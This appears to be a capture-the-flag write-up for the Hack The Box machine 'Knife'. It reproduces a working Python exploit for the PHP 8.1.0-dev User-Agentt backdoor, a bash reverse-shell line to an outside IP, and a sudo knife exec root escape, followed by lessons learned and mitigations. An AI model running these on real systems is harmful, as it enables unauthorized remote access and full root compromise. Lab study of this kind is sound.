# Knife

| | |
|---|---|
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Release / Retired** | 2021-05-22 |
| **Date solved** | 2026-12-20 |
| **IP** | `10.129.3.59` |

## Summary

Knife is an Easy-rated Linux machine running a web server with an exposed development version of PHP, 8.1.0-dev, which is vulnerable to an unauthenticated backdoor RCE affecting the `User-Agentt` HTTP header (a typo'd header name, with no assigned CVE). Exploiting this grants a shell as the user `james`. A sudo rule allows `james` to run `/usr/bin/knife` without a password; `knife exec` can be used to execute arbitrary Ruby code, including spawning a shell, resulting in a root shell.

**Attack chain:** Nmap scan → HTTP response headers reveal PHP 8.1.0-dev → known unauthenticated backdoor RCE via the `User-Agentt` header → public exploit script used to gain interactive command execution as `james` → shell upgraded via reverse netcat shell → `sudo -l` reveals passwordless rights to `/usr/bin/knife` → `knife exec -E 'exec "/bin/sh"'` run with sudo → root shell.

## Tools used

- Nmap
- curl
- Python (public exploit script)
- Netcat

## Enumeration

### Port scan

Full TCP port scan with service and default script detection:

```bash
nmap -sC -sV -p- -T4 -oN nmapscans/knife_machine 10.129.3.59
```

Notable results:

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 22 | SSH | OpenSSH 8.2 | |
| 80 | HTTP | Apache 2.4.41 | |

### Service enumeration

Checking the HTTP response headers on the web server:

```bash
curl -I http://10.129.3.59/
```

This revealed the `X-Powered-By` header disclosing the PHP version in use:

```
X-Powered-By: PHP/8.1.0-dev
```

A quick search for "php 8.1.0-dev vulnerability" identified a known, unauthenticated backdoor RCE affecting this specific development release (no CVE assigned). The vulnerability is triggered via a misspelled HTTP header, `User-Agentt` (two t's), whose value is passed to `zerodiumsystem()` and executed as a shell command.

## Foothold

### Vulnerability

PHP 8.1.0-dev contains a known backdoor: a crafted `User-Agentt` request header is evaluated and executed server-side via `zerodiumsystem(...)`, giving unauthenticated remote command execution.

Reference: [https://www.exploit-db.com/exploits/49933](https://www.exploit-db.com/exploits/49933)

### Exploitation

The public ExploitDB PoC script was used, which prompts for the target URL and then provides an interactive pseudo-shell by sending each command inside the `User-Agentt` header:

```python
#!/usr/bin/env python3
import os
import re
import requests
host = input("Enter the full host url:\n")
request = requests.Session()
response = request.get(host)
if str(response) == '<Response [200]>':
    print("\nInteractive shell is opened on", host, "\nCan't acces tty; job crontol turned off.")
    try:
        while 1:
            cmd = input("$ ")
            headers = {
                "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0",
                "User-Agentt": "zerodiumsystem('" + cmd + "');"
            }
            response = request.get(host, headers = headers, allow_redirects = False)
            current_page = response.text
            stdout = current_page.split('',1)
            text = print(stdout[0])
    except KeyboardInterrupt:
        print("Exiting...")
        exit
else:
    print("\r")
    print(response)
    print("Host is not available, aborting...")
    exit
```

Running the script and supplying the target URL yielded command execution as the user `james`. The shell returned by the script could not be upgraded to a PTY directly, so a reverse shell was caught instead:

```bash
nc -lnvp 4444
```

Triggered from the existing command-execution primitive:

```bash
bash -c "bash -i >& /dev/tcp/10.10.14.231/4444 0>&1"
```

This gave a proper interactive shell as `james`.

The user flag was found in `james`'s home directory:

```bash
find /home -type f -iname "user" 2>/dev/null
```

## Privilege escalation: user

N/A — initial foothold landed directly as the non-root user `james`; no further lateral movement to another user was required.

## Privilege escalation: root

Running `sudo -l` as `james` revealed a passwordless sudo entry for `/usr/bin/knife`.

`knife exec` allows execution of arbitrary Ruby code, which was leveraged to spawn a shell:

```bash
sudo /usr/bin/knife exec -E 'exec "/bin/sh"'
```

Since `knife` was run with sudo, the resulting shell ran as root. The `whoami` command confirmed root, and the final flag was found.

## Lessons learned

- Development/debug builds of software (e.g. `PHP 8.1.0-dev`) can carry undocumented backdoors not present in stable releases, and should never be exposed outside a controlled dev environment.
- HTTP response headers (`X-Powered-By`, `Server`, etc.) can leak precise version information that directly points to a known exploit.
- Granting passwordless sudo on general-purpose scripting/automation tools (like `knife`, which can execute arbitrary Ruby via `exec`) is equivalent to granting unrestricted root access.
- Always check `sudo -l` immediately after gaining a foothold; sudo misconfigurations are one of the most common and fastest routes to privilege escalation.

## Mitigations

- Never deploy development or pre-release software builds (e.g. `-dev` PHP builds) in production or externally reachable environments.
- Suppress or remove version-disclosing HTTP headers (`X-Powered-By`) on production web servers.
- Avoid granting sudo rights to tools capable of arbitrary code execution (Ruby, Python, Perl interpreters, `knife`, `gdb`, etc.) unless absolutely necessary, and scope such rules as narrowly as possible.
- Regularly audit `sudoers` entries for overly broad or dangerous command grants.

## References

- [ExploitDB: PHP 8.1.0-dev Backdoor RCE (49933)](https://www.exploit-db.com/exploits/49933)

*Flags intentionally omitted.*
